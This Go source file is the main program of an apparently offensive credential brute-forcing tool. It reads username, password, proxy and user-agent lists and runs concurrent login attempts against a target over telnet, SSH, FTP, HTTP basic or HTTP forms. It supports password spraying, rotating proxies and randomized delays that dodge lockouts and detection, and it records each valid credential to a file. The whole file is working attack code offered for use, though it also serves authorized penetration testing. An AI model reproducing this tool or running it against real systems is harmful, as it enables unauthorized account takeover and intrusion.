package main

import (
	"context"
	"flag"
	"fmt"
	"os"
	"sync"
	"sync/atomic"
	"time"
	"x25d/flags"
	"x25d/pkg"
	"x25d/protocols"
	"x25d/utils"

	"github.com/tomatome/grdp/glog"
)

func init() {
	glog.SetLevel(glog.NONE)
}

func main() {
	start := time.Now()
	flag.Parse()

	if *flags.Help {
		pkg.Usage()
		os.Exit(0)
	}

	if *flags.Target == "" || *flags.Userlist == "" || *flags.Passlist == "" {
		pkg.Usage()
		os.Exit(1)
	}

	if !utils.PortIsLive(*flags.Target) {
		fmt.Printf("%s Port is closed\n", utils.MINUS)
		os.Exit(1)
	}
	fmt.Printf("%s Port - %s is open\n", utils.ASTERIKS, *flags.Target)

	if *flags.Proto == "auto" {
		*flags.Proto = protocols.DetectProtoFromPort(*flags.Target)
		fmt.Printf("%s Auto-detected protocol: %s\n", utils.ASTERIKS, *flags.Proto)
	}

	users := utils.ReadLines(*flags.Userlist)
	passes := utils.ReadLines(*flags.Passlist)
	user_agents := utils.ReadLines(*flags.User_agent)
	var proxies []string
	if *flags.ProxyList != "" {
		proxies = utils.ReadLines(*flags.ProxyList)
	}

	total := len(users) * len(passes)
	var completed int64

	outFile, err := os.OpenFile(*flags.Output, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
	if err != nil {
		panic(err)
	}
	defer outFile.Close()

	fmt.Printf("%s Loaded %d users | %d passwords | %d user-agent | %d workers | %d proxies\n", utils.ASTERIKS, len(users), len(passes), len(user_agents), *flags.Workers, len(proxies))
	fmt.Printf("%s Target: %s | Protocol: %s\n", utils.ASTERIKS, *flags.Target, *flags.Proto)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	var wg sync.WaitGroup
	jobs := make(chan [2]string, 200)

	go func() {
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-ticker.C:
				done := atomic.LoadInt64(&completed)
				if done >= int64(total) {
					return
				}
				percent := float64(done) / float64(total) * 100
				fmt.Printf("\r%s Progress: [%d/%d] %.1f%%", utils.ASTERIKS, done, total, percent)
			case <-ctx.Done():
				return
			}
		}
	}()

	for i := 0; i < *flags.Workers; i++ {
		wg.Go(func() {
			for cred := range jobs {
				user, pass := cred[0], cred[1]
				var success bool

				switch *flags.Proto {
				case "telnet":
					success = protocols.TryTelnet(user, pass, *flags.Target, proxies)
				case "http-basic":
					success = protocols.TryHTTPBasic(user, pass, *flags.Target, proxies)
				case "http-form":
					success = protocols.TryHTTPForm(user, pass, *flags.Target, proxies)
				case "ssh":
					success = protocols.TrySSH(user, pass, *flags.Target, proxies)
				case "ftp":
					success = protocols.TryFTP(user, pass, *flags.Target, proxies)
				default:
					fmt.Printf("%s Unsupported protocol: %s\n", utils.MINUS, *flags.Proto)
					atomic.AddInt64(&completed, 1)
					continue
				}

				if success {
					hit := fmt.Sprintf("[%s] VALID: %s:%s\n", *flags.Proto, user, pass)
					fmt.Print(hit)
					outFile.WriteString(hit)
					outFile.Sync()
				}
				atomic.AddInt64(&completed, 1)
				time.Sleep(time.Duration(100+utils.RandInt(900)) * time.Millisecond)
			}
		})
	}

	if *flags.ReverseBrute {
		fmt.Printf("%s Reverse brute mode: one password → all users\n", utils.ASTERIKS)
		for _, pass := range passes {
			for _, user := range users {
				select {
				case jobs <- [2]string{user, pass}:
				case <-ctx.Done():
					close(jobs)
					wg.Wait()
					return
				}
			}
		}
	} else {
		fmt.Printf("%s Standard brute mode: one user → all passwords\n", utils.ASTERIKS)
		for _, u := range users {
			for _, p := range passes {
				select {
				case jobs <- [2]string{u, p}:
				case <-ctx.Done():
					close(jobs)
					wg.Wait()
					return
				}
			}
		}
	}

	close(jobs)
	wg.Wait()

	fmt.Printf("\r%s Progress: [%d/%d] 100.0%%\n", utils.ASTERIKS, total, total)

	end := time.Since(start)
	fmt.Printf("%s Brute force completed in %v.\n", utils.PLUS, end)
}
